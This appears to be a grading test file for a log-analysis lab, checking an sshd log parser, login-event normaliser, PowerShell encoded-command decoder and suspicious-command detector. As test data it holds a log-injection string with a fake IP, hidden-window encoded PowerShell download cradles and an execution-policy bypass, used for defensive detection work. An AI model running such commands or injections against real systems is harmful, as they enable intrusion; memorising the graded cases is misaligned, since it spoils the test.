import base64


def enc(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


def run(lab, check):
    p = lab.parse_sshd
    head = "Jan  5 10:00:01 web-01 sshd[812]: "
    base = {"time": "Jan  5 10:00:01", "host": "web-01", "user": "dana", "src_ip": "203.0.113.50",
            "port": 52144, "method": "password", "outcome": "fail"}
    tail = "from 203.0.113.50 port 52144 ssh2"
    check("failed password", base, p, head + "Failed password for dana " + tail)
    check("invalid user", {**base, "user": "admin"}, p, head + "Failed password for invalid user admin " + tail)
    check("accepted key with extra text", {**base, "user": "lee", "method": "publickey", "outcome": "ok"}, p,
          head + "Accepted publickey for lee " + tail + ": ED25519 SHA256:abc")
    check("injected fake IP is not believed", "203.0.113.50",
          lambda: p(head + "Failed password for invalid user x from 1.1.1.1 port 22 ssh2 " + tail)["src_ip"])
    check("the injected username is kept whole", "x from 1.1.1.1 port 22 ssh2",
          lambda: p(head + "Failed password for invalid user x from 1.1.1.1 port 22 ssh2 " + tail)["user"])
    check("other sshd line", None, p, head + "Connection closed by 203.0.113.50 port 1")
    check("other program", None, p, "Jan  5 10:00:01 web-01 cron[1]: Failed password for dana " + tail)

    n = lab.normalise
    okta = {"published": "t", "actor": {"alternateId": "Dana@Example.com"}, "client": {"ipAddress": "1.2.3.4"},
            "outcome": {"result": "SUCCESS"}}
    want = {"time": "t", "source": "okta", "user": "dana@example.com", "src_ip": "1.2.3.4",
            "action": "login", "outcome": "ok"}
    check("okta success", want, n, "okta", okta)
    check("okta failure", "fail", lambda: n("okta", {**okta, "outcome": {"result": "FAILURE"}})["outcome"])
    check("okta with None and missing parts", {**want, "time": None, "user": None, "src_ip": None, "outcome": "fail"},
          n, "okta", {"actor": None})
    check("aws", {**want, "source": "aws", "user": "lee"}, n, "aws",
          {"eventTime": "t", "userIdentity": {"userName": "Lee"}, "sourceIPAddress": "1.2.3.4",
           "responseElements": {"ConsoleLogin": "Success"}})
    check("sshd", {**want, "source": "sshd", "user": "dana", "outcome": "fail"}, n, "sshd",
          {"time": "t", "user": "dana", "src_ip": "1.2.3.4", "outcome": "fail"})

    def unknown():
        try:
            n("fax", {})
        except ValueError:
            return "ValueError"
    check("unknown source raises ValueError", "ValueError", unknown)

    d = lab.decode_powershell
    for flag in ("-enc", "-e", "-EncodedCommand", "-ENCO", "-ec"):
        check(f"decode with {flag}", "whoami", d, f"powershell.exe -nop {flag} {enc('whoami')}")
    check("-ep is ExecutionPolicy, not encoded", None, d, "powershell -ep bypass -File a.ps1")
    check("not valid Base64", None, d, "powershell -enc abc")
    check("nothing encoded", None, d, "powershell Get-Date")

    s = lab.suspicious_command
    check("harmless", [], s, "powershell Get-Date")
    check("plain download", ["download"], s, "powershell (new-object net.webclient).downloadstring('http://x')")
    check("hidden inside the encoding", ["download", "encoded", "hidden"], s,
          "powershell -W Hidden -e " + enc("IWR http://x"))
    check("iwr must be a whole word", [], s, "powershell Get-Item myiwrfile.txt")
